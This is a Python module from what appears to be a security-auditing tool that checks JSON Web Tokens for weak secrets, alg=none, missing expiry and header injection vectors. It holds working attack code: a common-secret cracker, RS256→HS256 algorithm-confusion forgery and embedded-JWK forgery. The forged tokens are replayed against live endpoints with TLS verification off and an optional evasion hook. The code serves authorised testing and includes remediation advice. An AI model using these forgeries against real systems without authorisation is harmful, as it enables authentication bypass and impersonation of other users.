"""JWT decoding, offline HMAC-secret cracking, and per-token audit findings."""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import logging
from typing import Optional

import httpx

from ..auth import AuthError, RoleManager
from ..models import Finding, OracleType, Severity
from .models import JwtAuditReport

logger = logging.getLogger("leo.jwtaudit")

# Small but high-yield list of secrets seen in real apps / tutorials.
COMMON_SECRETS: list[str] = [
    "secret", "secretkey", "secret123", "your-256-bit-secret", "supersecret",
    "mysecret", "jwtsecret", "jwt_secret", "jwt", "password", "passw0rd",
    "123456", "12345678", "qwerty", "admin", "changeme", "default", "test",
    "key", "token", "root", "letmein", "s3cr3t", "shhhh", "privatekey",
    "nodejs", "express", "app", "dev", "development", "production",
]

_HMAC_HASHES = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}

_SENSITIVE_CLAIMS = {"role", "roles", "isadmin", "is_admin", "admin", "scope",
                     "scopes", "permissions", "authorities", "groups"}

# Asymmetric JWT algorithms — candidates for algo confusion (RS256→HS256 attack).
_ASYMMETRIC_ALGS: frozenset[str] = frozenset(
    ("RS256", "RS384", "RS512", "ES256", "ES384", "ES512", "PS256", "PS384", "PS512")
)

# Common JWKS endpoint paths tried in order during algo-confusion detection.
_JWKS_PATHS: tuple[str, ...] = (
    "/api/auth/jwks",
    "/.well-known/jwks.json",
    "/jwks.json",
    "/oauth/jwks",
    "/api/jwks.json",
    "/auth/keys",
    "/.well-known/openid-configuration",  # may contain jwks_uri → follow it
)

# Auth-protected paths to test the forged HS256 token against.
_ALGO_CONFUSION_TEST_PATHS: tuple[str, ...] = (
    "/api/me",
    "/api/user/me",
    "/api/v1/me",
    "/api/v2/me",
    "/me",
    "/api/profile",
    "/api/user",
    "/api/v1/user",
    "/api/account",
)


def _b64url_decode(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def decode_jwt(token: str) -> Optional[dict]:
    """Decode a JWT's header + payload (no verification). ``None`` if not a JWT."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
    except (ValueError, json.JSONDecodeError):
        logger.debug("suppressed exception", exc_info=True)
        return None
    return {
        "header": header, "payload": payload,
        "signing_input": f"{parts[0]}.{parts[1]}".encode(),
        "signature": parts[2], "parts": parts,
    }


def crack_hmac_secret(token: str, wordlist: list[str] | None = None) -> Optional[str]:
    """Return the HMAC secret if it's in ``wordlist`` (offline, no requests)."""
    decoded = decode_jwt(token)
    if decoded is None:
        return None
    hashfn = _HMAC_HASHES.get((decoded["header"].get("alg") or "").upper())
    if hashfn is None:
        return None  # not an HMAC-signed token
    for secret in (wordlist or COMMON_SECRETS):
        sig = base64.urlsafe_b64encode(
            hmac.new(secret.encode(), decoded["signing_input"], hashfn).digest()
        ).rstrip(b"=").decode()
        if hmac.compare_digest(sig, decoded["signature"]):
            return secret
    return None


def audit_token(role: str, token: str, wordlist: list[str] | None = None) -> list[Finding]:
    """Audit one JWT and return findings (empty if the token isn't a JWT)."""
    decoded = decode_jwt(token)
    if decoded is None:
        return []
    header, payload = decoded["header"], decoded["payload"]
    alg = (header.get("alg") or "").upper()
    findings: list[Finding] = []

    def f(name, severity, description, tid, remediation):
        return Finding(
            scanner="jwtaudit", category="auth", target=f"role:{role}", host="",
            endpoint=f"role:{role}", name=name, description=description,
            severity=severity, tags=["jwt", "auth", "broken-authentication"],
            remediation=remediation, raw={"template-id": tid, "alg": alg},
            oracle_type=OracleType.MATH,
        )

    # 1) alg=none — the token is unsigned; the app trusts unsigned JWTs.
    if alg in ("NONE", ""):
        findings.append(f(
            f"JWT uses 'alg: none' (unsigned) — {role}", Severity.CRITICAL,
            "The role's token is unsigned (alg=none). An attacker can mint arbitrary "
            "tokens (e.g. an admin) with no signature.", f"jwt-alg-none-{role}",
            "Reject alg=none; pin the expected algorithm server-side.",
        ))

    # 2) Weak HMAC secret — offline crack (binary, zero false positives).
    secret = crack_hmac_secret(token, wordlist)
    if secret is not None:
        findings.append(f(
            f"JWT signing secret is guessable — {role}", Severity.CRITICAL,
            f"The {alg} signing secret was recovered offline ('{secret}'). Anyone can "
            "forge valid tokens for any user/role (full authentication bypass).",
            f"jwt-weak-secret-{role}",
            "Use a long, random secret (>=256 bits) from a secret manager; rotate the key.",
        ))

    # 3) No expiry — stolen tokens are valid forever.
    if "exp" not in payload:
        findings.append(f(
            f"JWT has no expiry (exp) — {role}", Severity.LOW,
            "The token has no 'exp' claim, so a leaked token never expires.",
            f"jwt-no-exp-{role}",
            "Add a short 'exp'; use refresh tokens for longer sessions.",
        ))

    # 4) Authorization claims carried client-side (informational).
    sensitive = sorted(k for k in payload if k.lower() in _SENSITIVE_CLAIMS)
    if sensitive:
        findings.append(f(
            f"JWT carries authorization claims client-side — {role}", Severity.INFO,
            f"The token includes claim(s) {', '.join(sensitive)}. Ensure authorization "
            "is enforced server-side and not trusted from the (forgeable) token alone.",
            f"jwt-authz-claims-{role}",
            "Treat token claims as untrusted input; verify privileges server-side.",
        ))

    # 5) kid / jku / x5u header injection vectors (sync, no HTTP needed).
    findings.extend(_check_kid_injection(role, token, decoded))

    # 6) jwk embedded-key header presence (informational offline check;
    #    active forge attack is in _check_jwk_forge, run from JwtAuditor.audit).
    findings.extend(_check_jwk_embed_presence(role, token, decoded))

    return findings


class JwtAuditor:
    """Audits the JWTs of every configured role."""

    def __init__(self, roles: RoleManager, wordlist: list[str] | None = None) -> None:
        self._roles = roles
        self._wordlist = wordlist or COMMON_SECRETS

    async def audit(self, base_url: Optional[str] = None) -> JwtAuditReport:
        """Obtain each role's live token and audit it.

        Args:
            base_url: Target base URL (e.g. ``https://api.example.com``).
                      When provided, also runs the async RS256→HS256 algorithm-confusion
                      attack and verifies ``kid``/``jku``/``x5u`` header injection.
                      When ``None``, only offline checks (alg=none, weak secret,
                      no-exp, authz claims, kid/jku/x5u header presence) are performed.
        """
        findings: list[Finding] = []
        audited: list[str] = []

        # Build one shared httpx client for all async network checks (algo confusion).
        _client: Optional[httpx.AsyncClient] = None
        if base_url:
            try:
                from .. import evasion  # type: ignore[attr-defined]
                kwargs = evasion.patch_client_kwargs(
                    {"follow_redirects": True, "verify": False}  # noqa: S501
                )
            except Exception:
                kwargs = {"follow_redirects": True, "verify": False}  # noqa: S501
            _client = httpx.AsyncClient(**kwargs)

        try:
            for role in self._roles.list_roles():
                try:
                    session = await self._roles.get_session(role)
                except AuthError as exc:
                    logger.warning("JWT audit: skipping role '%s': %s", role, exc)
                    continue
                token = (
                    session.token
                    or _jwt_from_headers(session.headers)
                    or _jwt_from_cookies(session.cookies)
                )
                if not token or not token.startswith("eyJ"):
                    continue  # not a JWT
                audited.append(role)
                # Offline checks (alg=none, weak secret, no-exp, authz claims, kid/jku/x5u).
                findings.extend(audit_token(role, token, self._wordlist))
                # Online check: RS256→HS256 algorithm confusion (active, needs base_url).
                if base_url and _client is not None:
                    decoded = decode_jwt(token)
                    if decoded is not None:
                        try:
                            algo_findings = await _check_algo_confusion(
                                role, token, decoded, base_url, _client
                            )
                            findings.extend(algo_findings)
                        except Exception as exc:
                            logger.debug("JWT algo confusion check error for '%s': %s", role, exc)
                        # Active: RFC 7515 §4.1.3 embedded-JWK forge — attacker crafts a
                        # token with their own public key in the header and signs with the
                        # matching private key. A server that trusts the ``jwk`` header
                        # verifies against attacker-supplied material → full auth bypass.
                        try:
                            jwk_findings = await _check_jwk_forge(
                                role, token, decoded, base_url, _client
                            )
                            findings.extend(jwk_findings)
                        except Exception as exc:
                            logger.debug("JWT jwk forge check error for '%s': %s", role, exc)
        finally:
            if _client is not None:
                await _client.aclose()

        return JwtAuditReport(
            audited_roles=audited, findings=findings,
            stats={"roles_audited": len(audited), "findings": len(findings)},
        )


#: Auth scheme prefixes to strip; some APIs send the bare JWT with none of these.
_JWT_SCHEMES: tuple[str, ...] = ("bearer ", "jwt ", "token ")
#: Headers that commonly carry a JWT besides the standard Authorization header.
_JWT_HEADER_NAMES: tuple[str, ...] = (
    "authorization", "x-access-token", "x-auth-token", "access-token",
    "x-token", "x-api-token",
)


def _jwt_from_headers(headers: dict) -> Optional[str]:
    """Extract a JWT from auth headers, tolerating a missing scheme prefix.

    Standard clients send ``Authorization: Bearer <jwt>``, but plenty of APIs
    (e.g. VAmPI) send the raw JWT with no ``Bearer `` prefix, or carry it in a
    custom header. Strip a known scheme if present, else take the raw value;
    return it only if it looks like a JWT. Without this, whole identities went
    unaudited for alg=none / crackable-HMAC (CALIBRATION BUG-5).
    """
    lower = {k.lower(): v for k, v in (headers or {}).items()}
    for name in _JWT_HEADER_NAMES:
        value = (lower.get(name) or "").strip()
        if not value:
            continue
        low = value.lower()
        for scheme in _JWT_SCHEMES:
            if low.startswith(scheme):
                value = value[len(scheme):].strip()
                break
        if value.startswith("eyJ"):
            return value
    return None


def _jwt_from_cookies(cookies: dict) -> Optional[str]:
    """Find a JWT stored in a session cookie (value looks like header.payload.sig)."""
    for value in (cookies or {}).values():
        v = (value or "").strip()
        if v.startswith("eyJ") and v.count(".") == 2:
            return v
    return None


# ---------------------------------------------------------------------------
# RS256 → HS256 algorithm confusion helpers
# ---------------------------------------------------------------------------

def _b64url_decode_int(s: str) -> int:
    """Decode a base64url big-endian integer (JWKS ``n`` / ``e`` fields)."""
    padded = s + "=" * (4 - len(s) % 4)
    return int.from_bytes(base64.urlsafe_b64decode(padded), "big")


def _rsa_pem_from_jwks(jwks: dict) -> Optional[bytes]:
    """Extract the first RSA public key from a JWKS document and return PEM bytes."""
    try:
        from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicNumbers
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.backends import default_backend
    except ImportError:
        logger.debug("suppressed exception", exc_info=True)
        return None
    for key in jwks.get("keys", []):
        if key.get("kty") == "RSA" and "n" in key and "e" in key:
            try:
                pub = RSAPublicNumbers(
                    _b64url_decode_int(key["e"]), _b64url_decode_int(key["n"])
                ).public_key(default_backend())
                return pub.public_bytes(
                    serialization.Encoding.PEM,
                    serialization.PublicFormat.SubjectPublicKeyInfo,
                )
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue
    return None


async def _fetch_jwks(
    base_url: str, client: httpx.AsyncClient
) -> tuple[Optional[bytes], Optional[str]]:
    """Try common JWKS paths; return (pem_bytes, jwks_url) for first RSA key, else (None, None)."""
    base = base_url.rstrip("/")
    for path in _JWKS_PATHS:
        url = base + path
        try:
            r = await client.get(url, headers={"Accept": "application/json"}, timeout=8.0)
            if r.status_code != 200:
                continue
            body = r.json()
            # OpenID config may redirect to a jwks_uri
            if "jwks_uri" in body:
                try:
                    r2 = await client.get(
                        body["jwks_uri"],
                        headers={"Accept": "application/json"},
                        timeout=8.0,
                    )
                    if r2.status_code == 200:
                        url = body["jwks_uri"]
                        body = r2.json()
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)
            pem = _rsa_pem_from_jwks(body)
            if pem:
                return pem, url
        except Exception:
            logger.debug("suppressed exception", exc_info=True)
            continue
    return None, None


def _rs256_to_hs256_forge(token: str, pem_pubkey: bytes) -> Optional[str]:
    """Re-sign a JWT changing alg to HS256, using the RSA public-key PEM as the HMAC secret.

    Preserves the original payload (all claims unchanged). This is the classic
    algorithm-confusion attack: a server that trusts the ``alg`` header will call
    ``verify(token, pubkey)`` where ``pubkey`` is the *public* key it publishes at
    ``/.well-known/jwks.json`` — which we already have — so the HMAC-SHA256
    verification passes and the forged token is accepted.
    """
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        header["alg"] = "HS256"
        new_header = base64.urlsafe_b64encode(
            json.dumps(header, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()
        signing_input = f"{new_header}.{parts[1]}".encode()
        sig = base64.urlsafe_b64encode(
            hmac.new(pem_pubkey, signing_input, hashlib.sha256).digest()
        ).rstrip(b"=").decode()
        return f"{new_header}.{parts[1]}.{sig}"
    except Exception:
        logger.debug("suppressed exception", exc_info=True)
        return None


async def _check_algo_confusion(
    role: str,
    token: str,
    decoded: dict,
    base_url: str,
    client: httpx.AsyncClient,
) -> list[Finding]:
    """Detect JWT RS256→HS256 algorithm confusion.

    1. Confirm token is asymmetrically signed (RS256/ES256/PS256 family).
    2. Fetch the server's JWKS and extract the RSA public key.
    3. Re-sign the original token with HS256 using the PEM bytes as the HMAC secret.
    4. Test the forged token on common auth-protected paths.
    5. Non-401/403 response → CRITICAL (server accepted forged token).
    """
    alg = (decoded["header"].get("alg") or "").upper()
    if alg not in _ASYMMETRIC_ALGS:
        return []

    pem, jwks_url = await _fetch_jwks(base_url, client)
    if pem is None or jwks_url is None:
        return []

    forged = _rs256_to_hs256_forge(token, pem)
    if forged is None:
        return []

    base = base_url.rstrip("/")
    confirmed_url: Optional[str] = None
    for path in _ALGO_CONFUSION_TEST_PATHS:
        try:
            r = await client.get(
                base + path,
                headers={"Authorization": f"Bearer {forged}", "Accept": "application/json"},
                timeout=8.0,
            )
            # 404/405/501/503 → endpoint doesn't exist or not applicable; 401/403 → rejected.
            # Anything else (200, 201, 400, 422, …) means the server parsed and trusted the token.
            if r.status_code not in (401, 403, 404, 405, 501, 503):
                confirmed_url = base + path
                break
        except Exception:
            logger.debug("suppressed exception", exc_info=True)
            continue

    if confirmed_url is None:
        return []

    return [Finding(
        scanner="jwtaudit",
        category="broken-auth",
        target=f"role:{role}",
        host=base_url,
        endpoint=confirmed_url,
        name=f"JWT Algorithm Confusion RS256→HS256 — {role}",
        description=(
            f"The server accepted a JWT signed with HS256 where the HMAC secret was "
            f"the RSA public key fetched from `{jwks_url}`. The original token for role "
            f"'{role}' was {alg}-signed; by changing `alg` to HS256 and re-signing with "
            f"the public key (published openly at the JWKS endpoint), the forged token "
            f"was accepted at `{confirmed_url}`. "
            f"An attacker who knows the public key can mint arbitrary tokens (any claims) "
            f"for any user — full authentication bypass."
        ),
        severity=Severity.CRITICAL,
        tags=["jwt", "algorithm-confusion", "rs256-hs256", "auth-bypass", "a02", "T1550.001"],
        remediation=(
            "Pin the allowed algorithm server-side — never trust `alg` from the token. "
            "Pass `algorithms=['RS256']` (or equivalent) to the verify call. "
            "Rotate the signing key pair and invalidate all existing tokens."
        ),
        raw={
            "template-id": f"jwt-algo-confusion-{role}",
            "alg": alg,
            "jwks_url": jwks_url,
            "confirmed_url": confirmed_url,
        },
        oracle_type=OracleType.BINARY,
    )]


def _check_kid_injection(role: str, token: str, decoded: dict) -> list[Finding]:
    """Check JWT header for kid / jku / x5u injection vectors.

    * ``kid`` — if the server uses the Key ID to look up a file or DB row,
      values like ``../../dev/null`` (null HMAC secret) or SQL payloads bypass auth.
    * ``jku`` / ``x5u`` — attacker-controlled URL; server may fetch and trust a
      crafted key document → authentication bypass via SSRF.
    """
    header = decoded["header"]
    alg = (header.get("alg") or "").upper()
    findings: list[Finding] = []

    def _f(name: str, severity: Severity, description: str, tid: str,
            remediation: str, extra_tags: list[str]) -> Finding:
        return Finding(
            scanner="jwtaudit", category="auth", target=f"role:{role}", host="",
            endpoint=f"role:{role}", name=name, description=description,
            severity=severity,
            tags=["jwt", "auth", "broken-authentication"] + extra_tags,
            remediation=remediation,
            raw={"template-id": tid, "alg": alg, "header": header},
            oracle_type=OracleType.MATH,
        )

    kid = header.get("kid")
    if kid is not None:
        findings.append(_f(
            name=f"JWT kid header — path traversal / SQLi injection vector — {role}",
            severity=Severity.HIGH,
            description=(
                f"The token for role '{role}' contains a `kid` (Key ID) header "
                f"(value: `{kid!r}`). If the server uses `kid` to locate the signing "
                f"key — e.g. reads `keys/{kid}.pem` or queries "
                f"`SELECT key FROM keys WHERE id='{kid}'` — it is vulnerable to "
                f"path traversal (`kid=../../dev/null` yields an empty HMAC secret "
                f"allowing alg=HS256 with an empty key) or SQL injection."
            ),
            tid=f"jwt-kid-injection-{role}",
            remediation=(
                "Validate `kid` against a fixed allowlist of known key IDs. "
                "Never use it raw as a file path or SQL value; use parameterised queries."
            ),
            extra_tags=["kid-injection", "path-traversal", "T1212"],
        ))

    jku = header.get("jku")
    if jku:
        findings.append(_f(
            name=f"JWT jku header — SSRF / key confusion vector — {role}",
            severity=Severity.HIGH,
            description=(
                f"The token for role '{role}' contains a `jku` (JWK Set URL) header "
                f"pointing to `{jku}`. An attacker can forge a token with `jku` pointing "
                f"to an attacker-controlled server hosting a crafted JWKS; if the server "
                f"fetches and trusts that URL, the attacker-supplied key is used for "
                f"verification — full authentication bypass via SSRF."
            ),
            tid=f"jwt-jku-injection-{role}",
            remediation=(
                "Never trust `jku` from the token header. "
                "Pin the JWKS URL in server configuration; "
                "verify any `jku` value against a strict allowlist before fetching."
            ),
            extra_tags=["jku-injection", "ssrf", "T1190"],
        ))

    x5u = header.get("x5u")
    if x5u:
        findings.append(_f(
            name=f"JWT x5u header — SSRF / certificate confusion vector — {role}",
            severity=Severity.HIGH,
            description=(
                f"The token for role '{role}' contains an `x5u` (X.509 URL) header "
                f"pointing to `{x5u}`. Like `jku`, an attacker can point this at a "
                f"crafted certificate endpoint to make the server trust an attacker-supplied "
                f"public key — full authentication bypass."
            ),
            tid=f"jwt-x5u-injection-{role}",
            remediation=(
                "Never trust `x5u` from the token header. "
                "Pin the certificate URL in server configuration; "
                "validate the certificate chain against a fixed CA set."
            ),
            extra_tags=["x5u-injection", "ssrf", "T1190"],
        ))

    return findings


# ---------------------------------------------------------------------------
# RFC 7515 §4.1.3 embedded-JWK forge — attacker-controlled key in ``jwk`` header
# ---------------------------------------------------------------------------


def _check_jwk_embed_presence(role: str, token: str, decoded: dict) -> list[Finding]:
    """Offline check: flag the presence of a ``jwk`` header on an incoming token.

    A legitimate token from an identity provider should not carry the full public
    key inline — the server should look it up by ``kid`` from a pinned JWKS. A
    token that arrives with ``jwk`` in the header suggests the server accepts
    self-attesting keys, which is the attack precondition for the active
    ``_check_jwk_forge`` probe.
    """
    header = decoded["header"]
    if "jwk" not in header:
        return []
    alg = (header.get("alg") or "").upper()
    return [Finding(
        scanner="jwtaudit", category="auth", target=f"role:{role}", host="",
        endpoint=f"role:{role}",
        name=f"JWT header carries an embedded ``jwk`` — {role}",
        description=(
            f"The token for role '{role}' includes an embedded public key in the "
            f"``jwk`` header (RFC 7515 §4.1.3). If the server verifies against the "
            "self-attesting key from the header, an attacker can generate their own "
            "RSA keypair, embed the public half in the header, sign with the private "
            "half, and bypass authentication for any user."
        ),
        severity=Severity.HIGH,
        tags=["jwt", "auth", "jwk-embed", "broken-authentication", "a02"],
        remediation=(
            "Never verify a JWT against a key embedded in the token itself. Pin the "
            "verification key(s) server-side; reject tokens whose header carries "
            "``jwk`` / ``jku`` / ``x5u`` / ``x5c``."
        ),
        raw={"template-id": f"jwt-jwk-embed-{role}", "alg": alg, "header": header},
        oracle_type=OracleType.MATH,
    )]


def _b64url_encode_int(n: int) -> str:
    """Encode a big-endian integer as base64url — RFC 7518 §2 for JWK ``n``/``e``."""
    length = (n.bit_length() + 7) // 8
    return base64.urlsafe_b64encode(n.to_bytes(length, "big")).rstrip(b"=").decode()


def _forge_jwt_with_embedded_jwk(payload: dict) -> Optional[tuple[str, dict]]:
    """Generate an attacker RSA keypair, embed the public key in the ``jwk`` header,
    and sign the payload with the private half. Returns ``(token, jwk_public)``.

    Returns ``None`` if the ``cryptography`` library is unavailable.
    """
    try:
        from cryptography.hazmat.primitives.asymmetric import rsa, padding
        from cryptography.hazmat.primitives import hashes
    except ImportError:
        logger.debug("suppressed exception", exc_info=True)
        return None

    priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pub_numbers = priv.public_key().public_numbers()
    jwk_public = {
        "kty": "RSA",
        "n": _b64url_encode_int(pub_numbers.n),
        "e": _b64url_encode_int(pub_numbers.e),
    }
    header = {"alg": "RS256", "typ": "JWT", "jwk": jwk_public}
    header_b64 = base64.urlsafe_b64encode(
        json.dumps(header, separators=(",", ":")).encode()
    ).rstrip(b"=").decode()
    payload_b64 = base64.urlsafe_b64encode(
        json.dumps(payload, separators=(",", ":")).encode()
    ).rstrip(b"=").decode()
    signing_input = f"{header_b64}.{payload_b64}".encode()
    signature = priv.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())
    sig_b64 = base64.urlsafe_b64encode(signature).rstrip(b"=").decode()
    return f"{header_b64}.{payload_b64}.{sig_b64}", jwk_public


async def _check_jwk_forge(
    role: str,
    token: str,
    decoded: dict,
    base_url: str,
    client: httpx.AsyncClient,
) -> list[Finding]:
    """Active: forge a JWT with attacker key embedded in the ``jwk`` header + replay.

    RFC 7515 §4.1.3 allows a token to carry the verification key inline. A server
    that reads it from the header instead of pinning trusted keys accepts any
    self-signed token — an attacker mints tokens for arbitrary claims (admin,
    another user's id, arbitrary scopes).

    The forge preserves the ORIGINAL payload (all claims unchanged) so the same
    token is still valid-looking to any claim-driven authorization layer; only
    the signature key path differs. A non-401/403 on a protected path is CRIT.
    """
    alg = (decoded["header"].get("alg") or "").upper()
    # Only meaningful when the server is already trusting header-driven key
    # material for signature verification (RS/ES/PS family). HMAC tokens have
    # no header-key path to hijack.
    if alg not in _ASYMMETRIC_ALGS:
        return []

    forged_pair = _forge_jwt_with_embedded_jwk(decoded["payload"])
    if forged_pair is None:
        return []
    forged, jwk_public = forged_pair

    base = base_url.rstrip("/")
    confirmed_url: Optional[str] = None
    for path in _ALGO_CONFUSION_TEST_PATHS:
        try:
            r = await client.get(
                base + path,
                headers={"Authorization": f"Bearer {forged}", "Accept": "application/json"},
                timeout=8.0,
            )
            # Same tri-state as algo-confusion: 401/403 = rejected, 404/405/501/503 =
            # endpoint doesn't apply, anything else = server parsed + trusted the token.
            if r.status_code not in (401, 403, 404, 405, 501, 503):
                confirmed_url = base + path
                break
        except Exception:
            logger.debug("suppressed exception", exc_info=True)
            continue

    if confirmed_url is None:
        return []

    return [Finding(
        scanner="jwtaudit",
        category="broken-auth",
        target=f"role:{role}",
        host=base_url,
        endpoint=confirmed_url,
        name=f"JWT jwk header — embedded-key forgery accepted — {role}",
        description=(
            f"The server accepted a JWT whose header embedded a freshly generated "
            f"attacker-controlled RSA public key (``jwk``, RFC 7515 §4.1.3). The token "
            f"for role '{role}' was replaced with a forged one carrying the same claims, "
            f"signed with the attacker's private key, and accepted at `{confirmed_url}`. "
            f"An attacker can mint tokens with ARBITRARY claims (any user_id, any role, "
            f"any tenant) and authenticate as anyone — full authentication bypass."
        ),
        severity=Severity.CRITICAL,
        tags=["jwt", "jwk-embed", "auth-bypass", "a02", "T1550.001"],
        remediation=(
            "Never verify a JWT against a key sourced from the token header. Pin the "
            "verification key(s) server-side (via ``kid`` against a fixed JWKS pulled "
            "at configuration time); reject any token whose header carries ``jwk`` / "
            "``jku`` / ``x5u`` / ``x5c``."
        ),
        raw={
            "template-id": f"jwt-jwk-forge-{role}",
            "alg": alg,
            "jwk_public": jwk_public,
            "confirmed_url": confirmed_url,
        },
        oracle_type=OracleType.BINARY,
    )]
